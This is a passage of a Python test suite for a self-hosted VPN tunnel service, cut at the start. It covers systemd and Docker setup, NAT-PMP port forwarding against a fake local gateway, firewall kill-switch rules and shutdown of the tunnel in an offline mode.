        assert vpn.index('ExecStartPre=/bin/rm -f /run/wrolpi-vpn/status.json') < vpn.index('wrolpi-vpn-netns.sh up')
        torrent = (REPOSITORY / 'etc/raspberrypios/wrolpi-torrent.service').read_text()
        wait = torrent.index('/run/wrolpi-vpn/status.json')
        assert wait < torrent.index('ExecStart=/usr/bin/qbittorrent-nox')
        assert 'ExecStartPre=' in torrent[torrent.rindex('\n', 0, wait):wait]

    def test_units_installed_and_enabled(self):
        for script in ('repair.sh', 'pi-gen/stage2/04-wrolpi/03-run-chroot.sh',
                       'debian-live-config/config/includes.chroot/usr/local/sbin/wrolpi-bootstrap.sh',
                       'etc/raspberrypios/wrolpi.target'):
            assert 'wrolpi-vpn.service' in (REPOSITORY / script).read_text(), script

    def test_repair_restarts_a_running_tunnel(self):
        """An upgrade (which ends with repair.sh) must load a new tunnel.py: `systemctl start wrolpi.target` leaves a
        running tunnel on the old code.  Torrents are restarted with it (they run in its namespace, behind its kill
        switch).  try-restart: neither is started if it was not running."""
        repair = (REPOSITORY / 'repair.sh').read_text()
        restart = 'systemctl try-restart wrolpi-vpn.service wrolpi-torrent.service'
        assert restart in repair
        assert repair.index(restart) < repair.index('systemctl start wrolpi.target')

    def test_packages(self):
        for packages in ('pi-gen/stage2/04-wrolpi/01-packages-nr',
                         'debian-live-config/config/package-lists/wrolpi.list.chroot'):
            lines = (REPOSITORY / packages).read_text().splitlines()
            for package in ('nftables', 'openvpn', 'wireguard-tools'):
                assert package in lines, (packages, package)
        upgrade = (REPOSITORY / 'scripts/upgrade.sh').read_text()
        assert 'nftables openvpn wireguard-tools' in upgrade

    def test_docker(self):
        dockerfile = (REPOSITORY / 'docker/vpn/Dockerfile').read_text()
        assert 'COPY controller/vpn/tunnel.py /app/tunnel.py' in dockerfile
        for package in ('nftables', 'openvpn', 'wireguard-tools', 'python3-yaml'):
            assert package in dockerfile
        compose = yaml.safe_load((REPOSITORY / 'docker-compose.yml').read_text())
        vpn = compose['services']['vpn']
        assert 'NET_ADMIN' in vpn['cap_add']
        assert 'MEDIA_DIRECTORY=/vpn-media' in vpn['environment']
        assert '${MEDIA_DIRECTORY:-./test}/config:/vpn-media/config:ro' in vpn['volumes']
        assert 'vpn-run:/run/wrolpi-vpn' in vpn['volumes']
        assert 'vpn-run:/run/wrolpi-vpn' in compose['services']['controller']['volumes']

    def test_standalone(self):
        """The Docker image copies tunnel.py alone, so it imports only the standard library and PyYAML."""
        source = (REPOSITORY / 'controller/vpn/tunnel.py').read_text()
        imports = {line.split()[1].split('.')[0] for line in source.splitlines()
                   if line.startswith(('import ', 'from '))}
        assert 'controller' not in imports
        assert imports - {'yaml'} <= set(__import__('sys').stdlib_module_names)


class FakeNATPMPGateway:
    """A NAT-PMP gateway on localhost which forwards `port`, or answers with `result`."""

    def __init__(self, port=51413, result=0, lifetime=60, stray_first=False, answer=True):
        import socket
        import threading
        self.port, self.result, self.lifetime, self.stray_first, self.answer = port, result, lifetime, stray_first, \
            answer
        self.requests = []
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.sock.bind(('127.0.0.1', 0))
        self.address = self.sock.getsockname()
        threading.Thread(target=self.serve, daemon=True).start()

    def serve(self):
        import struct
        while True:
            try:
                request, client = self.sock.recvfrom(64)
            except OSError:
                return
            self.requests.append(struct.unpack('!BBHHHI', request))
            if not self.answer:
                continue
            op = request[1]
            if self.stray_first:
                # An answer to some other request comes first; it must be ignored.
                self.sock.sendto(struct.pack('!BBHI', 0, 128, 0, 1) + bytes(4), client)
            self.sock.sendto(struct.pack('!BBHIHHI', 0, 128 + op, self.result, 1, 0, self.port, self.lifetime), client)

    def close(self):
        self.sock.close()


@pytest.fixture
def natpmp_gateway(monkeypatch):
    gateways = []

    def make(**kwargs):
        gateway = FakeNATPMPGateway(**kwargs)
        gateways.append(gateway)
        monkeypatch.setattr(tunnel, 'NATPMP_PORT', gateway.address[1])
        return gateway

    yield make
    for gateway in gateways:
        gateway.close()


class TestNATPMP:

    def test_map(self, natpmp_gateway):
        gateway = natpmp_gateway(port=51413, stray_first=True)
        assert tunnel.natpmp_map('127.0.0.1', 'udp') == (51413, 60)
        assert tunnel.natpmp_map('127.0.0.1', 'tcp') == (51413, 60)
        # As Proton documents (`natpmpc -a 1 0 udp 60`): no internal port, external port 1, 60 seconds.
        assert gateway.requests == [(0, 1, 0, 0, 1, 60), (0, 2, 0, 0, 1, 60)]

    def test_refused(self, natpmp_gateway):
        natpmp_gateway(result=2)
        with pytest.raises(tunnel.NATPMPError, match='not authorized'):
            tunnel.natpmp_map('127.0.0.1', 'tcp')

    def test_no_answer(self, natpmp_gateway):
        gateway = natpmp_gateway(answer=False)
        with pytest.raises(tunnel.NATPMPError, match='P2P server'):
            tunnel.natpmp_request('127.0.0.1', bytes([0, 2]) + bytes(10), timeout=0.05, tries=3)
        # Retried.
        assert len(gateway.requests) == 3

    def test_pushed_gateway(self):
        line = "PUSH: Received control message: 'PUSH_REPLY,route-gateway 10.8.0.1,topology subnet'"
        assert tunnel.pushed_gateway(line) == '10.8.0.1'
        assert tunnel.pushed_gateway('Initialization Sequence Completed') is None


class TestPortForwarding:

    @pytest.fixture
    def connected_tunnel(self, media, tmp_path, fake_system):
        (media / 'config/vpn/wireguard.conf').write_text(WIREGUARD)
        write_endpoints(tunnel.RUN_DIR, WIREGUARD, {'vpn.example.com': ['203.0.113.5']})
        write_settings(media, enabled=True, config_file='vpn/wireguard.conf', port_forwarding='natpmp')
        t = tunnel.Tunnel(media, tunnel.RUN_DIR, tmp_path / 'resolv.conf')
        t.start()
        return t

    def test_forwarded_port_is_renewed_at_half_its_lifetime(self, connected_tunnel, monkeypatch):
        calls = []
        monkeypatch.setattr(tunnel, 'natpmp_map', lambda gateway, proto: calls.append((gateway, proto)) or (51413, 60))
        now = [1000.0]
        monkeypatch.setattr(tunnel.time, 'monotonic', lambda: now[0])

        connected_tunnel.step()
        # Proton's gateway is its DNS server.
        assert calls == [('10.2.0.1', 'udp'), ('10.2.0.1', 'tcp')]
        assert read_status()['forwarded_port'] == 51413

        now[0] += 29
        connected_tunnel.step()
        assert len(calls) == 2
        now[0] += 2
        connected_tunnel.step()
        assert len(calls) == 4
        assert read_status()['forwarded_port'] == 51413

    def test_a_changed_port_is_reported(self, connected_tunnel, monkeypatch):
        ports = iter([51413, 51413, 60000, 60000])
        monkeypatch.setattr(tunnel, 'natpmp_map', lambda gateway, proto: (next(ports), 60))
        connected_tunnel.step()
        connected_tunnel.port_forwarding_renewed = 0.0
        connected_tunnel.step()
        assert read_status()['forwarded_port'] == 60000

    def test_refused_keeps_the_vpn_up_and_says_why(self, connected_tunnel, monkeypatch):
        def refuse(gateway, proto):
            raise tunnel.NATPMPError('The VPN refused to forward a port: not authorized')

        monkeypatch.setattr(tunnel, 'natpmp_map', refuse)
        connected_tunnel.step()
        status = read_status()
        assert status['state'] == 'connected'
        assert status['forwarded_port'] is None
        assert status['warnings'] == ['The VPN refused to forward a port: not authorized']

    def test_gateway_setting_wins(self, connected_tunnel, media, monkeypatch):
        calls = []
        monkeypatch.setattr(tunnel, 'natpmp_map', lambda gateway, proto: calls.append(gateway) or (51413, 60))
        write_settings(media, enabled=True, config_file='vpn/wireguard.conf', port_forwarding='natpmp',
                       natpmp_gateway='10.64.0.1')
        connected_tunnel.step()
        assert set(calls) == {'10.64.0.1'}

    def test_only_the_forwarded_port_is_open(self, connected_tunnel, monkeypatch, fake_system):
        ports = iter([51413, 51413, 60000, 60000])
        monkeypatch.setattr(tunnel, 'natpmp_map', lambda gateway, proto: (next(ports), 60))
        connected_tunnel.step()
        assert fake_system.rulesets()[-1] == \
            'flush set inet wrolpi_vpn listen_ports\nadd element inet wrolpi_vpn listen_ports { 51413 }\n'
        # Unchanged: the kill switch is left alone.
        count = len(fake_system.rulesets())
        connected_tunnel.step()
        assert len(fake_system.rulesets()) == count
        # A new port replaces the old one.
        connected_tunnel.port_forwarding_renewed = 0.0
        connected_tunnel.step()
        assert fake_system.rulesets()[-1].endswith('listen_ports { 60000 }\n')

    def test_refused_port_closes_it(self, connected_tunnel, monkeypatch, fake_system):
        monkeypatch.setattr(tunnel, 'natpmp_map', lambda gateway, proto: (51413, 60))
        connected_tunnel.step()

        def refuse(gateway, proto):
            raise tunnel.NATPMPError('refused')

        monkeypatch.setattr(tunnel, 'natpmp_map', refuse)
        connected_tunnel.port_forwarding_renewed = 0.0
        connected_tunnel.step()
        assert fake_system.rulesets()[-1] == 'flush set inet wrolpi_vpn listen_ports\n'

    def test_wrol_mode_takes_the_tunnel_down(self, connected_tunnel, media, fake_system):
        connected_tunnel.step()
        assert 'vpn0' in fake_system.links
        (media / 'config' / '.wrol_mode').touch()
        connected_tunnel.step()
        assert 'vpn0' not in fake_system.links
        assert fake_system.rulesets()[-1] == tunnel.build_ruleset(UPLINK, [])
        status = read_status()
        assert status['state'] == 'wrol_mode'
        assert 'WROL Mode' in status['error']
        # Back up once WROL Mode ends.
        (media / 'config' / '.wrol_mode').unlink()
        connected_tunnel.step()
        assert 'vpn0' in fake_system.links

    def test_wrol_mode_in_wrolpi_yaml_takes_the_tunnel_down(self, connected_tunnel, media, fake_system):
        """wrolpi.yaml is the source of truth; the flag file may not have been written (e.g. a hand-edited config
        while the API is down)."""
        connected_tunnel.step()
        assert 'vpn0' in fake_system.links
        (media / 'config' / 'wrolpi.yaml').write_text('wrol_mode: true\n')
        connected_tunnel.step()
        assert 'vpn0' not in fake_system.links
        assert read_status()['state'] == 'wrol_mode'
        (media / 'config' / 'wrolpi.yaml').write_text('wrol_mode: false\n')
        connected_tunnel.step()
        assert 'vpn0' in fake_system.links

    def test_wrol_mode_in_the_apis_config_directory(self, media, tmp_path, fake_system, monkeypatch):
        """In Docker the Controller's config directory is not the API's; the tunnel also reads the API's, where the
        API writes .wrol_mode and wrolpi.yaml."""
        api_config = tmp_path / 'api-config'
        api_config.mkdir()
        monkeypatch.setenv('WROLPI_CONFIG_DIRECTORY', str(api_config))
        (media / 'config/vpn/wireguard.conf').write_text(WIREGUARD)
        write_endpoints(tunnel.RUN_DIR, WIREGUARD, {'vpn.example.com': ['203.0.113.5']})
        write_settings(media, enabled=True, config_file='vpn/wireguard.conf')
        t = tunnel.Tunnel(media, tunnel.RUN_DIR, tmp_path / 'resolv.conf')
        t.start()
        t.step()
        assert 'vpn0' in fake_system.links
        (api_config / '.wrol_mode').touch()
        t.step()
        assert 'vpn0' not in fake_system.links
        assert read_status()['state'] == 'wrol_mode'
        (api_config / '.wrol_mode').unlink()
        (api_config / 'wrolpi.yaml').write_text('wrol_mode: true\n')
        t.step()
        assert read_status()['state'] == 'wrol_mode'

    def test_docker_gives_the_tunnel_the_apis_config(self):
        compose = yaml.safe_load((REPOSITORY / 'docker-compose.yml').read_text())
        vpn = compose['services']['vpn']
        assert 'WROLPI_CONFIG_DIRECTORY=/media/wrolpi/config' in vpn['environment']
        assert any(v.split(':')[1] == '/media/wrolpi/config' for v in vpn['volumes'] if isinstance(v, str))

    def test_unreadable_wrolpi_yaml_is_not_wrol_mode(self, connected_tunnel, media, fake_system):
        (media / 'config' / 'wrolpi.yaml').write_text('{not yaml')
        connected_tunnel.step()
        assert 'vpn0' in fake_system.links

    def test_not_asked_unless_natpmp(self, connected_tunnel, media, monkeypatch):
        monkeypatch.setattr(tunnel, 'natpmp_map', mock.Mock(side_effect=AssertionError('asked')))
        write_settings(media, enabled=True, config_file='vpn/wireguard.conf', port_forwarding='fixed',
                       forwarded_port=51413)
        connected_tunnel.step()
        assert read_status()['forwarded_port'] == 51413
